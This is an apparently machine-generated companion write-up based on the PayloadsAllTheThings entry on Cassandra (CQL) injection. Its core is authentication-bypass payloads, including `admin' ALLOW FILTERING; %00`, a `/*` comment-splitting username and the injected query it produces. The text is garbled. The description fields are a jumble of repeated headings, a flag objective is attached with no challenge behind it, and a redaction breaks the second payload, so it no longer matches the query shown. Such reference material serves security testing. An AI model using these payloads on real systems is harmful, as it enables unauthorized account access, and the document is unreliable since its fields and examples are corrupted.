# Cassandra Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-46EFE74B31E3DA93`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/Cassandra Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/Cassandra%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

CQL Injection Limitations Cassandra Comment Cassandra Login Bypass Example #1 Example #2 References

## Concept

CQL Injection Limitations Cassandra Comment Cassandra Login Bypass Example #1 Example #2 References

## Objective

Reproduce the documented solution for Cassandra Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Cassandra Comment
- Example #1
- Example #2
- Example #2 (command 2)

## Phases

### analysis: Cassandra Comment

Perform the documented Cassandra Comment step.

Documented artifact:
/* Cassandra Comment */

### analysis: Example #1

Perform the documented Example #1 step.

Documented artifact:
username: admin' ALLOW FILTERING; %00
password: ANY

### analysis: Example #2

The injection would look like the following SQL query

Documented artifact:
username: admin'/*
password: <REDACTED_SECRET> pass>'

### analysis: Example #2 (command 2)

The injection would look like the following SQL query

Documented artifact:
SELECT * FROM users WHERE user = 'admin'/*' AND pass = '*/and pass>'' ALLOW FILTERING;

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/Cassandra Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/Cassandra%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
